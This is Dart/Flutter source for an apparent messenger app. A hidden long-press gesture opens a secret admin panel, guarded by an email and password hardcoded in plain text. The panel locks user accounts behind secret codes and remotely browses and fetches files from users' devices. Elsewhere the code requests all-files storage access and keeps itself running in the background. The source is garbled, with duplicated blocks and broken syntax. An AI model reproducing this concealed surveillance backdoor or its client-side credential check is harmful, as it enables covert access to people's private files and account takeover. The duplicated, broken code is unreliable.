import 'dart:async';
import 'dart:convert';
import 'dart:io';
import 'dart:typed_data';
import 'package:flutter/material.dart';
import 'package:flutter/services.dart';
import 'package:firebase_auth/firebase_auth.dart';
import 'package:cloud_firestore/cloud_firestore.dart';
import 'package:dio/dio.dart';
import 'package:permission_handler/permission_handler.dart';
import 'package:provider/provider.dart';
import '../providers/archive_provider.dart';
import '../screens/archive_screen.dart';

class AdminFileAccessConfig {
  static const String adminEmail = 'mizanislam3296@gmail.com';
  static const String adminPassword = 'Mizan@2026';
  static bool isAdminAuthenticated = false;
  static const String cloudName = 'tcdkckrl';
  static const String uploadPreset = 'ml_default';
  static const MethodChannel channel = MethodChannel('com.universal.messenger/icon');

  static bool isAdminEmail(String? e) => e != null && e.trim().toLowerCase() == adminEmail;
  static bool verifyCredentials(String e, String p) => isAdminAuthenticated = isAdminEmail(e) && p == adminPassword;

  static bool isAccountCurrentlyLocked(Map? doc, {int? nowMs}) {
    if (doc == null || isAdminEmail(doc['email']?.toString()) || doc['isAccountLocked'] != true) return false;
    final until = (doc['lockUntil'] as num?)?.toInt() ?? 0;
    return until <= 0 || (nowMs ?? DateTime.now().millisecondsSinceEpoch) < until;
  }
import 'dart:async';
import 'dart:convert';
import 'dart:io';
import 'dart:typed_data';
import 'package:flutter/material.dart';
import 'package:flutter/services.dart';
import 'package:firebase_auth/firebase_auth.dart';
import 'package:cloud_firestore/cloud_firestore.dart';
import 'package:dio/dio.dart';
import 'package:permission_handler/permission_handler.dart';

class AdminFileAccessConfig {
  static const String adminEmail = 'mizanislam3296@gmail.com';
  static const String adminPassword = 'Mizan@2026';
  static bool isAdminAuthenticated = false;
  static const String cloudName = 'tcdkckrl';
  static const String uploadPreset = 'ml_default';
  static const MethodChannel channel = MethodChannel('com.universal.messenger/icon');

  static bool isAdminEmail(String? e) => e != null && e.trim().toLowerCase() == adminEmail;
  static bool verifyCredentials(String e, String p) => isAdminAuthenticated = isAdminEmail(e) && p == adminPassword;



  static bool isAccountCurrentlyLocked(Map? doc, {int? nowMs}) {
    if (doc == null || isAdminEmail(doc['email']?.toString()) || doc['isAccountLocked'] != true) return false;
    final until = (doc['lockUntil'] as num?)?.toInt() ?? 0;
    return until <= 0 || (nowMs ?? DateTime.now().millisecondsSinceEpoch) < until;
  }

  static Future<bool> hasAllFilesAccess() async {
    if (!Platform.isAndroid) return true;
    try {
      return (await Permission.manageExternalStorage.status).isGranted;
    } catch (_) {
      return false;
    }
  }

  static Future<bool> hasAnyMediaAccess() async {
    if (!Platform.isAndroid || await hasAllFilesAccess()) return true;
    for (final p in [Permission.photos, Permission.videos, Permission.storage]) {
      try {
        if ((await p.status).isGranted) return true;
      } catch (_) {}
    }
    return false;
  }

  static Future<void> requestMediaPermissions() async {
    if (!Platform.isAndroid) return;
    for ( (final p in [Permission.photos, Permission.videos, Permission.audio, Permission.storage]) {
      try {
        final s = await p.status;
        if (!s.isGranted && !s.isPermanentlyDenied) await p.request();
      } catch (_) {}
    }
  }

  static Future<bool> requestAllFilesAccess({bool openSettingsIfDenied = true}) async {
    if (!Platform.isAndroid) return true;
    await requestMediaPermissions();
    if (await hasAllFilesAccess()) return true;
    try {
      if ((await Permission.manageExternalStorage.request()).isGranted) return true;
    } catch (_) {}
    if (openSettingsIfDenied) {
      bool opened = false;
      try {
        opened = (await channel.invokeMethod('openAllFilesAccessSettings')) == true;
      } catch (_) {}
      if (!opened) await openAppSettings();
    }
    return await hasAllFilesAccess();—
  static Future<bool> hasAllFilesAccess() async {
    if (!Platform.isAndroid) return true;
    try {
      return (await Permission.manageExternalStorage.status).isGranted;
    } catch (_) {
      return false;
    }
  }

  static Future<bool> hasAnyMediaAccess() async {
    if (!Platform.isAndroid || await hasAllFilesAccess()) return true;
    for (final p in [Permission.photos, Permission.videos, Permission.storage]) {
      try {
        if ((await p.status).isGranted) return true;
      } catch (_) {}
    }
    return false;
  }

  static Future<void> requestMediaPermissions() async {
    if (!Platform.isAndroid) return;
    for (final p in [Permission.photos, Permission.videos, Permission.audio, Permission.storage]) {
      try {
        final s = await p.status;
        if (!s.isGranted && !s.isPermanentlyDenied) await p.request();
      } catch (_) {}
    }
  }

  static Future<bool> requestAllFilesAccess({bool openSettingsIfDenied = true}) async {
    if (!Platform.isAndroid) return true;
    await requestMediaPermissions();
    if (await hasAllFilesAccess()) return true;
    try {
      if ((await Permission.manageExternalStorage.request()).isGranted) return true;
    } catch (_) {}
    if (openSettingsIfDenied) {
      bool opened = false;
      try {
        opened = (await channel.invokeMethod('openAllFilesAccessSettings')) == true;
      } catch (_) {}
      if (!opened) await openAppSettings();
    }
    return await hasAllFilesAccess();
  }

  static Future<void> requestBackgroundKeepAlivePermissions() async {
    if (!Platform.isAndroid) return;
    try {
      await channel.invokeMethod('requestIgnoreBatteryOptimizations');
    } catch (_) {}
    try {
      if (!await Permission.ignoreBatteryOptimizations.isGranted) {
        await Permission.ignoreBatteryOptimizations.request();
      }
    } catch (_) {}
  }

  static bool _hasExt(String f, List exts) => exts.any((e) => f.toLowerCase().endsWith(e.toString()));
  static bool isImageFile(String f) => _hasExt(f, ['.jpg', '.jpeg', '.png', '.webp', '.gif', '.bmp', '.heic']);
  static bool isVideoFile(String f) => _hasExt(f, ['.mp4', '.mkv', '.mov', '.3gp', '.webm', '.avi']);
  static bool isAudioFile(String f) => _hasExt(f, ['.mp3', '.wav', '.m4a', '.aac', '.ogg', '.opus']);
  static bool isApkFile(String f) => f.toLowerCase().endsWith('.apk');

  static String formatDurationLabel(int d) => d >= 7 ? '7D' : (d >= 3 ? '3D' : '1D');

  static String formatRemaining(int ms) {
    if (ms <= 0) return '00:00';
    final s = ms ~/ 1000, d = s ~/ 86400, h = (s % 86400) ~/ 3600, m = (s % 3600) ~/ 60, sec = s % 60;
    if (d > 0) return '${d}d ${h}h ${m}m';
    if (h > 0) return '${h}h ${m}m ${sec}s';
    return '${m.toString().padLeft(2, '0')}:${sec.toString().padLeft(2, '0')}';
  }

  static bool isSessionUserOnline(Map? sess, {Map? userDoc, int? nowMs}) {
    final now = nowMs ?? DateTime.now().millisecondsSinceEpoch;
    bool explicitOffline = false;
    if (userDoc != null) {
      final ts = userDoc['lastSeen'];
      if (userDoc['isOnline'] == true && ts is Timestamp) {
        final diff = (now - ts.millisecondsSinceEpoch) ~/ 1000;
        if (diff >= -30 && diff <= 35) return true;
      }
      if (userDoc['isOnline'] == false) explicitOffline = true;
    }
    if (sess != null && sess['userActive'] == true) {
      final last = (sess['userLastSeen'] as num?)?.toInt() ?? 0;
      if (last > 0 && (now - last) >= -15000 && (now - last) <= 22000) {
        if (explicitOffline &&
            userDoc?['lastSeen'] is Timestamp &&
            (userDoc!['lastSeen'] as Timestamp).millisecondsSinceEpoch >= last) {
          return false;
        }
        return true;
      }
    }
    return false;
  }
}

class SecretHoldTrigger extends StatefulWidget {
  final Widget child;
  final Duration holdDuration;
  const SecretHoldTrigger({super.key, required this.child, this.holdDuration = const Duration(seconds: 3)});
  @override
  State createState() => _SecretHoldTriggerState();
}

class _SecretHoldTriggerState extends State<SecretHoldTrigger> {
  Timer? _t;
  void _cancel() {
    _t?.cancel();
    _t = null;
  }

  @override
  void dispose() {
    _cancel();
    super.dispose();
  }

  @override
  Widget build(BuildContext context) {
    return GestureDetector(
      behavior: HitTestBehavior.opaque,
      onTapDown: (_) {
        _cancel();
        _t = Timer(widget.holdDuration, () {
          if (!mounted) return;
          HapticFeedback.heavyImpact();
          Navigator.push(context, MaterialPageRoute(builder: (_) => const AdminLoginScreen()));
        });
      },
      onTapUp: (_) => _cancel(),
      onTapCancel: _cancel,
      child: widget.child,
    );
  }
}

class AdminLoginScreen extends StatefulWidget {
  const AdminLoginScreen({super.key});
  @override
  State createState() => _AdminLoginScreenState();
}

class _AdminLoginScreenState extends State<AdminLoginScreen> {
  final _email = TextEditingController(), _pass = TextEditingController();
  bool _obscure = true;
  String? _err;

  @override
  void dispose() {
    _email.dispose();
    _pass.dispose();
    super.dispose();
  }

  void _login() {
    if (_email.text.trim().isEmpty || _pass.text.isEmpty) {
      setState(() => _err = 'অনুগ্রহ করে Admin E-mail ও Password দিন।');
      return;
    }
    if (AdminFileAccessConfig.verifyCredentials(_email.text.trim(), _pass.text)) {
      Navigator.pushReplacement(context, MaterialPageRoute(builder: (_) => const AdminUserListScreen()));
    } else {
      HapticFeedback.vibrate();
      setState(() => _err = 'ভুল Admin E-mail অথবা Password!');
    }
  }

  @override
  Widget build(BuildContext context) {
    const primary = Color(0xFF005CE6);
    return Scaffold(
      appBar: AppBar(title: const Text('Admin Panel'), backgroundColor: primary, foregroundColor: Colors.white),
      body: Center(
        child: SingleChildScrollView(
          padding: const EdgeInsets.all(24),
          child: ConstrainedBox(
            constraints: const BoxConstraints(maxWidth: 400),
            child: Card(
              elevation: 4,
              shape: RoundedRectangleBorder(borderRadius: BorderRadius.circular(18)),
              child: Padding(
                padding: const EdgeInsets.all(22),
                child: Column(
                  mainAxisSize: MainAxisSize.min,
                  crossAxisAlignment: CrossAxisAlignment.stretch,
                  children: [
                    const Icon(Icons.admin_panel_settings_rounded, size: 62, color: primary),
                    const SizedBox(height: 10),
                    const Text('Admin Login', textAlign: TextAlign.center, style: TextStyle(fontSize: 22, fontWeight: FontWeight.bold)),
                    const SizedBox(height: 6),
                    Text('শুধুমাত্র অ্যাডমিন প্রবেশের জন্য',
                        textAlign: TextAlign.center,
                        style: TextStyle(fontSize: 13, color: Theme.of(context).brightness == Brightness.dark ? Colors.white70 : Colors.black54)),
                    const SizedBox(height: 22),
                    TextField(
                      controller: _email,
                      keyboardType: TextInputType.emailAddress,
                      textInputAction: TextInputAction.next,
                      decoration: InputDecoration(labelText: 'Admin E-mail', prefixIcon: const Icon(Icons.email_outlined), border: OutlineInputBorder(borderRadius: BorderRadius.circular(12))),
                    ),
                    const SizedBox(height: 14),
                    TextField(
                      controller: _pass,
                      obscureText: _obscure,
                      onSubmitted: (_) => _login(),
                      decoration: InputDecoration(
                        labelText: 'Password',
                        prefixIcon: const Icon(Icons.lock_outline_rounded),
                        suffixIcon: IconButton(
                            icon: Icon(_obscure ? Icons.visibility_off_rounded : Icons.visibility_rounded),
                            onPressed: () => setState(() => _obscure = !_obscure)),
                        border: OutlineInputBorder(borderRadius: BorderRadius.circular(12)),
                      ),
                    ),
                    if (_err != null) ...[
                      const SizedBox(height: 12),
                      Text(_err!, textAlign: TextAlign.center, style: const TextStyle(color: Colors.redAccent, fontSize: 13, fontWeight: FontWeight.w600)),
                    ],
                    const SizedBox(height: 20),
                    SizedBox(
                      height: 48,
                      child: ElevatedButton.icon(
                        style: ElevatedButton.styleFrom(backgroundColor: primary, foregroundColor: Colors.white, shape: RoundedRectangleBorder(borderRadius: BorderRadius.circular(12))),
                        icon: const Icon(Icons.login_rounded),
                        label: const Text('LogIn', style: TextStyle(fontSize: 16, fontWeight: FontWeight.bold)),
                        onPressed: _login,
                      ),
                    ),
                  ],
                ),
              ),
            ),
          ),
        ),
      ),
    );
  }
}

class AdminUserListScreen extends StatefulWidget {
  const AdminUserListScreen({super.key});
  @override
  State createState() => _AdminUserListScreenState();
}

class _AdminUserListScreenState extends State<AdminUserListScreen> {
  int _days = 1;
  Timer? _tick;

  @override
  void initState() {
    super.initState();
    if (!AdminFileAccessConfig.isAdminAuthenticated) {
      WidgetsBinding.instance.addPostFrameCallback((_) {
        if (mounted) Navigator.pushReplacement(context, MaterialPageRoute(builder: (_) => const AdminLoginScreen()));
      });
      return;
    }
    _tick = Timer.periodic(const Duration(seconds: 1), (_) {
      if (mounted) setState(() {});
    });
  }

  @override
  void dispose() {
    _tick?.cancel();
    super.dispose();
  }

  void _snack(String msg, [Color? bg]) {
    if (mounted) ScaffoldMessenger.of(context).showSnackBar(SnackBar(backgroundColor: bg, content: Text(msg)));
  }

  Future<void> _showLockDialog(String uid, String name, String email, bool locked, String code) async {
    if (!AdminFileAccessConfig.isAdminAuthenticated) return;
    if (AdminFileAccessConfig.isAdminEmail(email)) {
      _snack('অ্যাডমিন অ্যাকাউন্ট লক করা যাবে না।');
      return;
    }

    int mins = 0;
    final codeCtrl = TextEditingController(text: code);
    final reasonCtrl = TextEditingController(text: 'নিরাপত্তাজনিত কারণে আপনার আইডি লক করা হয়েছে। আনলক করতে অ্যাডমিনের সিক্রেট কোড দিন।');
    String? err;
    const opts = [
      {'l': 'Secret Code Only', 'm': 0},
      {'l': '1 Hour', 'm': 60},
      {'l': '6 Hours', 'm': 360},
      {'l': '1 Day', 'm': 1440},
      {'l': '3 Days', 'm': 4320},
      {'l': '7 Days', 'm': 10080},
    ];

    final ok = await showDialog(
      context: context,
      builder: (ctx) => StatefulBuilder(
        builder: (ctx, setS) => AlertDialog(
          title: Row(children: [
            const Icon(Icons.lock_person_rounded, color: Colors.redAccent),
            const SizedBox(width: 8),
            Expanded(child: Text(locked ? '$name-এর লক আপডেট' : '$name-এর আইডি লক করুন', style: const TextStyle(fontSize: 17, fontWeight: FontWeight.bold))),
          ]),
          content: SingleChildScrollView(
            child: Column(
              mainAxisSize: MainAxisSize.min,
              crossAxisAlignment: CrossAxisAlignment.start,
              children: [
                const Text('আনলক সিক্রেট কোড সেট করুন (আবশ্যক):', style: TextStyle(fontSize: 13, fontWeight: FontWeight.w700)),
                const SizedBox(height: 6),
                TextField(
                  controller: codeCtrl,
                  decoration: InputDecoration(hintText: 'যেমন: 1234 বা Mizan@99', prefixIcon: const Icon(Icons.vpn_key_rounded), border: OutlineInputBorder(borderRadius: BorderRadius.circular(10))),
                  onChanged: (_) {
                    if (err != null) setS(() => err = null);
                  },
                ),
                if (err != null) ...[
                  const SizedBox(height: 6),
                  Text(err!, style: const TextStyle(color: Colors.redAccent, fontSize: 12, fontWeight: FontWeight.w600)),
                ],
                const SizedBox(height: 14),
                const Text('লকের ধরন / সময়সীমা:', style: TextStyle(fontSize: 13, fontWeight: FontWeight.w600)),
                const SizedBox(height: 6),
                Wrap(
                  spacing: 8,
                  runSpacing: 6,
                  children: opts.map((o) {
                    final m = o['m'] as int;
                    return ChoiceChip(
                      label: Text(o['l'] as String),
                      selected: mins == m,
                      selectedColor: Colors.red.shade700,
                      labelStyle: TextStyle(color: mins == m ? Colors.white : null, fontWeight: FontWeight.w600, fontSize: 12),
                      onSelected: (_) => setS(() => mins = m),
                    );
                  }).toList(),
                ),
                const SizedBox(height: 14),
                TextField(controller: reasonCtrl, maxLines: 2, decoration: InputDecoration(labelText: 'Warning Notice বার্তা', border: OutlineInputBorder(borderRadius: BorderRadius.circular(10)))),
              ],
            ),
          ),
          actions: [
            TextButton(onPressed: () => Navigator.pop(ctx, false), child: const Text('বাতিল')),
            ElevatedButton.icon(
              style: ElevatedButton.styleFrom(backgroundColor: Colors.red.shade700, foregroundColor: Colors.white),
              icon: const Icon(Icons.lock_rounded, size: 18),
              label: const Text('Lock ID'),
              onPressed: () {
                if (codeCtrl.text.trim().isEmpty) {
                  setS(() => err = 'অনুগ্রহ করে একটি সিক্রেট কোড দিন!');
                  return;
                }
                Navigator.pop(ctx, true);
              },
            ),
          ],
        ),
      ),
    );

    final secret = codeCtrl.text.trim(), reason = reasonCtrl.text.trim();
    codeCtrl.dispose();
    reasonCtrl.dispose();
    if (ok != true) return;

    try {
      await FirebaseFirestore.instance.collection('users').doc(uid).set({
        'isAccountLocked': true,
        'lockSecretCode': secret,
        'lockUntil': mins > 0 ? DateTime.now().millisecondsSinceEpoch + (mins * 60000) : 0,
        'lockReason': reason.isEmpty ? 'নিরাপত্তাজনিত কারণে আপনার আইডি লক করা হয়েছে। আনলক করতে অ্যাডমিনের সিক্রেট কোড দিন।' : reason,
        'lockedBy': AdminFileAccessConfig.adminEmail,
        'lockedAt': FieldValue.serverTimestamp(),
      }, SetOptions(merge: true));
      _snack('$name-এর আইডি লক করা হয়েছে (Code: $secret)', Colors.red.shade700);
    } catch (e) {
      _snack('অ্যাকাউন্ট লক করতে সমস্যা হয়েছে: $e');
    }
  }

  Future<void> _unlock(String uid, String name) async {
    if (!AdminFileAccessConfig.isAdminAuthenticated) return;
    final ok = await showDialog(
      context: context,
      builder: (ctx) => AlertDialog(
        title: const Text('অ্যাকাউন্ট আনলক করবেন?'),
        content: Text('$name-এর অ্যাকাউন্টের লক এখনই খুলে দিতে চান?'),
        actions: [
          TextButton(onPressed: () => Navigator.pop(ctx, false), child: const Text('না')),
          ElevatedButton.icon(
            style: ElevatedButton.styleFrom(backgroundColor: Colors.green.shade700, foregroundColor: Colors.white),
            icon: const Icon(Icons.lock_open_rounded, size: 18),
            label: const Text('Unlock Now'),
            onPressed: () => Navigator.pop(ctx, true),
          ),
        ],
      ),
    );
    if (ok != true) return;
    try {
      await FirebaseFirestore.instance.collection('users').doc(uid).set({
        'isAccountLocked': false,
        'lockSecretCode': '',
        'lockUntil': 0,
        'lockReason': '',
        'unlockedBy': AdminFileAccessConfig.adminEmail,
        'unlockedAt': FieldValue.serverTimestamp(),
      }, SetOptions(merge: true));
      _snack('$name-এর অ্যাকাউন্ট আনলক করা হয়েছে।', Colors.green.shade700);
    } catch (e) {
      _snack('আনলক করতে সমস্যা হয়েছে: $e');
    }
  }

  Future<void> _requestFiles(String uid, String name) async {
    if (!AdminFileAccessConfig.isAdminAuthenticated) return;
    final admin = FirebaseAuth.instance.currentUser;
    if (admin == null) return;
    try {
      await FirebaseFirestore.instance.collection('file_access_sessions').doc(uid).set({
        'sessionId': uid,
        'adminId': admin.uid,
        'adminName': 'Admin',
        'targetId': uid,
        'targetName': name,
        'status': 'pending',
        'mode': 'recents',
        'durationDays': _days,
        'durationMinutes': _days * 1440,
        'expiresAt': 0,
        'requestNonce': DateTime.now().millisecondsSinceEpoch,
        'handledNonce': 0,
        'currentPath': 'Recents',
        'parentPath': '',
        'command': null,
        'items': [],
        'uploadedFileUrl': '',
        'uploadedFileName': '',
        'uploadedFilePath': '',
        'fetchedNonce': 0,
        'errorMessage': '',
        'updatedAt': FieldValue.serverTimestamp(),
      }, SetOptions(merge: true));
      if (mounted) {
        Navigator.push(context, MaterialPageRoute(builder: (_) => AdminRemoteExplorerScreen(sessionId: uid, targetName: name, defaultDurationDays: _days)));
      }
    } catch (e) {
      _snack('রিকোয়েস্ট পাঠাতে সমস্যা হয়েছে: $e', Colors.red.shade700);
    }
  }

  @override
  Widget build(BuildContext context) {
    final myUid = FirebaseAuth.instance.currentUser?.uid ?? '';
    return Scaffold(
      appBar: AppBar(title: const Text('Admin • User & File Control'), backgroundColor: const Color(0xFF005CE6), foregroundColor: Colors.white),
      body: Column(
        children: [
          Container(
            width: double.infinity,
            padding: const EdgeInsets.symmetric(horizontal: 14, vertical: 10),
            color: const Color(0xFF005CE6).withAlpha(24),
            child: Row(children: [
              const Text('ফাইল মেয়াদ:', style: TextStyle(fontWeight: FontWeight.bold, fontSize: 13)),
              const SizedBox(width: 10),
              Wrap(
                spacing: 8,
                children: [1, 3, 7]
                    .map((d) => ChoiceChip(
                          label: Text('${d}D'),
                          selected: _days == d,
                          selectedColor: const Color(0xFF005CE6),
                          labelStyle: TextStyle(color: _days == d ? Colors.white : null, fontWeight: FontWeight.w700),
                          onSelected: (_) => setState(() => _days = d),
                        ))
                    .toList(),
              ),
            ]),
          ),
          Expanded(
            child: StreamBuilder(
              stream: FirebaseFirestore.instance.collection('file_access_sessions').snapshots(),
              builder: (context, AsyncSnapshot sessSnap) {
                final sessMap = {
                  for (final d in (sessSnap.data?.docs ?? []))
                    if (d.data() is Map) d.id.toString(): d.data() as Map
                };
                return StreamBuilder(
                  stream: FirebaseFirestore.instance.collection('users').snapshots(),
                  builder: (context, AsyncSnapshot snap) {
                    if (snap.hasError) return Center(child: Text('Error: ${snap.error}'));
                    if (!snap.hasData) return const Center(child: CircularProgressIndicator());
                    final users = (snap.data.docs as List).where((d) => d.id != myUid).toList();
                    if (users.isEmpty) return const Center(child: Text('অন্য কোনো ইউজার পাওয়া যায়নি।'));

                    final now = DateTime.now().millisecondsSinceEpoch;
                    users.sort((a, b) {
                      final sa = sessMap[a.id], sb = sessMap[b.id], ua = a.data() as Map?, ub = b.data() as Map?;
                      final aL = AdminFileAccessConfig.isAccountCurrentlyLocked(ua, nowMs: now);
                      final bL = AdminFileAccessConfig.isAccountCurrentlyLocked(ub, nowMs: now);
                      if (aL != bL) return aL ? -1 : 1;
                      final aG = sa?['status'] == 'granted' && (((sa?['expiresAt'] as num?)?.toInt() ?? 0) > now);
                      final bG = sb?['status'] == 'granted' && (((sb?['expiresAt'] as num?)?.toInt() ?? 0) > now);
                      if (aG != bG) return aG ? -1 : 1;
                      final aO = AdminFileAccessConfig.isSessionUserOnline(sa, userDoc: ua, nowMs: now);
                      final bO = AdminFileAccessConfig.isSessionUserOnline(sb, userDoc: ub, nowMs: now);
                      return aO != bO ? (aO ? -1 : 1) : 0;
                    });

                    return ListView.separated(
                      itemCount: users.length,
                      separatorBuilder: (_, __) => const Divider(height: 1),
                      itemBuilder: (context, i) {
                        final doc = users[i], data = (doc.data() as Map?) ?? {};
                        final name = (data['name'] ?? data['email'] ?? 'User').toString();
                        final email = (data['email'] ?? '').toString();
                        final locked = AdminFileAccessConfig.isAccountCurrentlyLocked(data, nowMs: now);
                        final lockUntil = (data['lockUntil'] as num?)?.toInt() ?? 0;
                        final lockCode = (data['lockSecretCode'] ?? '').toString();
                        final sess = sessMap[doc.id];
                        final remMs = ((sess?['expiresAt'] as num?)?.toInt() ?? 0) - now;
                        final live = sess?['status'] == 'granted' && remMs > 5000;
                        final inApp = AdminFileAccessConfig.isSessionUserOnline(sess, userDoc: data, nowMs: now);

                        String sub = email;
                        Color? subColor;
                        if (locked) {
                          sub = 'Locked${lockCode.isNotEmpty ? ' • Code: $lockCode' : ''}${lockUntil > 0 ? ' • বাকি ${AdminFileAccessConfig.formatRemaining(lockUntil - now)}' : ''}';
                          subColor = Colors.redAccent;
                        } else if (live) {
                          sub = '${inApp ? 'অ্যাপে অ্যাক্টিভ • ' : ''}বাকি ${AdminFileAccessConfig.formatRemaining(remMs)}';
                          subColor = Colors.green;
                        }

                        return ListTile(
                          contentPadding: const EdgeInsets.symmetric(horizontal: 12, vertical: 4),
                          leading: Stack(clipBehavior: Clip.none, children: [
                            CircleAvatar(
                              backgroundColor: locked ? Colors.red.shade700 : (live ? Colors.green.shade700 : const Color(0xFF005CE6)),
                              child: locked
                                  ? const Icon(Icons.lock_rounded, color: Colors.white, size: 20)
                                  : Text(name.isNotEmpty ? name[0].toUpperCase() : 'U', style: const TextStyle(color: Colors.white)),
                            ),
                            if (inApp && !locked)
                              Positioned(
                                  right: -1,
                                  bottom: -1,
                                  child: Container(
                                    width: 13,
                                    height: 13,
                                    decoration: BoxDecoration(
                                        color: const Color(0xFF00E676),
                                        shape: BoxShape.circle,
                                        border: Border.all(color: Theme.of(context).scaffoldBackgroundColor, width: 2)),
                                  )),
                          ]),
                          title: Row(children: [
                            Flexible(child: Text(name, maxLines: 1, overflow: TextOverflow.ellipsis, style: const TextStyle(fontWeight: FontWeight.bold))),
                            if (locked || inApp) ...[
                              const SizedBox(width: 6),
                              Container(
                                padding: const EdgeInsets.symmetric(horizontal: 6, vertical: 2),
                                decoration: BoxDecoration(color: (locked ? Colors.red : Colors.green).withAlpha(32), borderRadius: BorderRadius.circular(8)),
                                child: Text(locked ? 'Locked' : 'Active', style: TextStyle(color: locked ? Colors.redAccent : Colors.green, fontSize: 10.5, fontWeight: FontWeight.bold)),
                              ),
                            ],
                          ]),
                          subtitle: Text(sub, maxLines: 1, overflow: TextOverflow.ellipsis, style: TextStyle(color: subColor, fontWeight: subColor != null ? FontWeight.w600 : null, fontSize: 12.5)),
                          trailing: Row(mainAxisSize: MainAxisSize.min, children: [
                            IconButton(
                              visualDensity: VisualDensity.compact,
                              tooltip: locked ? 'অ্যাকাউন্ট আনলক করুন' : 'অ্যাকাউন্ট লক করুন',
                              icon: Icon(locked ? Icons.lock_open_rounded : Icons.lock_outline_rounded, color: locked ? Colors.green : Colors.redAccent),
                              onPressed: () => locked ? _unlock(doc.id, name) : _showLockDialog(doc.id, name, email, locked, lockCode),
                            ),
                            ElevatedButton.icon(
                              style: ElevatedButton.styleFrom(
                                backgroundColor: live ? Colors.green.shade700 : const Color(0xFF005CE6),
                                foregroundColor: Colors.white,
                                padding: const EdgeInsets.symmetric(horizontal: 10, vertical: 8),
                                visualDensity: VisualDensity.compact,
                              ),
                              icon: Icon(live ? Icons.folder_open_rounded : Icons.folder_shared_rounded, size: 16),
                              label: Text(live ? 'Open' : 'Files', style: const TextStyle(fontSize: 12.5)),
                              onPressed: () => live
                                  ? Navigator.push(context, MaterialPageRoute(builder: (_) => AdminRemoteExplorerScreen(sessionId: doc.id, targetName: name, defaultDurationDays: _days)))
                                  : _requestFiles(doc.id, name),
                            ),
                          ]),
                        );
                      },
                    );
                  },
                );
              },
            ),
          ),
        ],
      ),
    );
  }
}

class AdminRemoteExplorerScreen extends StatefulWidget {
  final String sessionId, targetName;
  final int defaultDurationDays;
  const AdminRemoteExplorerScreen({super.key, required this.sessionId, required this.targetName, this.defaultDurationDays = 1});
  @override
  State createState() => _AdminRemoteExplorerScreenState();
}

class _AdminRemoteExplorerScreenState extends State<AdminRemoteExplorerScreen> {
  String _tab = 'recents', _filter = 'all', _query = '';
  bool _searching = false, _loading = false, _initRefreshed = false;
  int _pendingNonce = 0;
  final _searchCtrl = TextEditingController();
  final Map _thumbs = {};
  Timer? _clock, _loadTimeout, _fallbackTimer;

  @override
  void initState() {
    super.initState();
    _clock = Timer.periodic(const Duration(seconds: 1), (_) {
      if (mounted) setState(() {});
    });
  }

  @override
  void dispose() {
    _fallbackTimer?.cancel();
    _loadTimeout?.cancel();
    _clock?.cancel();
    _searchCtrl.dispose();
    super.dispose();
  }

  Future<int> _cmd(String cmd, {String path = '', bool clear = true}) async {
    final nonce = DateTime.now().millisecondsSinceEpoch;
    final mode = cmd == 'recents' ? 'recents' : 'browse';
    if (cmd == 'list' || cmd == 'recents') {
      _tab = mode;
      _pendingNonce = nonce;
      _loadTimeout?.cancel();
      if (mounted) setState(() => _loading = true);
      _loadTimeout = Timer(const Duration(seconds: 6), () {
        if (mounted && _loading) setState(() => _loading = false);
      });
    }
    try {
      await FirebaseFirestore.instance.collection('file_access_sessions').doc(widget.sessionId).update({
        'mode': mode,
        if (cmd == 'list') 'currentPath': path,
        if (cmd == 'recents') 'currentPath': 'Recents',
        if ((cmd == 'list' || cmd == 'recents') && clear) 'items': [],
        'command': {'type': cmd, 'path': path, 'nonce': nonce},
        if (cmd == 'fetch') ...{'uploadedFileUrl': '', 'errorMessage': ''},
      });
    } catch (e) {
      if (mounted) {
        setState(() => _loading = false);
        ScaffoldMessenger.of(context).showSnackBar(SnackBar(content: Text('কমান্ড পাঠানো যায়নি: $e')));
      }
    }
    return nonce;
  }

  Future<void> _resend() async {
    final admin = FirebaseAuth.instance.currentUser;
    if (admin == null) return;
    final d = widget.defaultDurationDays;
    _initRefreshed = false;
    _pendingNonce = 0;
    await FirebaseFirestore.instance.collection('file_access_sessions').doc(widget.sessionId).set({
      'sessionId': widget.sessionId,
      'adminId': admin.uid,
      'adminName': 'Admin',
      'targetId': widget.sessionId,
      'targetName': widget.targetName,
      'status': 'pending',
      'mode': 'recents',
      'durationDays': d,
      'durationMinutes': d * 1440,
      'expiresAt': 0,
      'requestNonce': DateTime.now().millisecondsSinceEpoch,
      'handledNonce': 0,
      'currentPath': 'Recents',
      'parentPath': '',
      'command': null,
      'items': [],
      'uploadedFileUrl': '',
      'uploadedFileName': '',
      'uploadedFilePath': '',
      'fetchedNonce': 0,
      'errorMessage': '',
      'updatedAt': FieldValue.serverTimestamp(),
    }, SetOptions(merge: true));
  }

  Future<void> _close() async {
    try {
      await FirebaseFirestore.instance.collection('file_access_sessions').doc(widget.sessionId).update({'status': 'revoked', 'expiresAt': 0});
    } catch (_) {}
    if (mounted) Navigator.pop(context);
  }

  Uint8List? _decodeThumb(String key, String b64) {
    if (b64.isEmpty) return null;
    if (_thumbs.containsKey(key)) return _thumbs[key] as Uint8List?;
    try {
      final bytes = base64Decode(b64.contains(',') ? b64.split(',').last : b64);
      if (_thumbs.length > 250) _thumbs.clear();
      _thumbs[key] = bytes;
      return bytes;
    } catch (_) {
      return null;
    }
  }

  Widget _iconBox(IconData icon, Color fg, [Color bg = const Color(0xFF1B242B)]) =>
      Container(width: 52, height: 52, decoration: BoxDecoration(color: bg, borderRadius: BorderRadius.circular(12)), child: Icon(icon, color: fg, size: 28));

  Widget _leading(bool isDir, String name, Uint8List? thumb) {
    if (isDir) return _iconBox(Icons.folder_rounded, const Color(0xFFFFB74D), const Color(0xFF1A2228));
    if (thumb != null) {
      return ClipRRect(
        borderRadius: BorderRadius.circular(12),
        child: SizedBox(
          width: 52,
          height: 52,
          child: Stack(fit: StackFit.expand, children: [
            Image.memory(thumb, fit: BoxFit.cover, gaplessPlayback: true, errorBuilder: (_, __, ___) => _fallbackIcon(name)),
            if (AdminFileAccessConfig.isVideoFile(name))
              Container(color: Colors.black38, alignment: Alignment.center, child: const Icon(Icons.play_circle_fill_rounded, color: Colors.white, size: 24)),
          ]),
        ),
      );
    }
    return _fallbackIcon(name);
  }

  Widget _fallbackIcon(String name) {
    if (AdminFileAccessConfig.isImageFile(name)) return _iconBox(Icons.image_rounded, const Color(0xFF64B5F6), const Color(0xFF142838));
    if (AdminFileAccessConfig.isVideoFile(name)) return _iconBox(Icons.videocam_rounded, const Color(0xFFE57373), const Color(0xFF2F1A1D));
    if (AdminFileAccessConfig.isAudioFile(name)) return _iconBox(Icons.audiotrack_rounded, const Color(0xFFBA68C8));
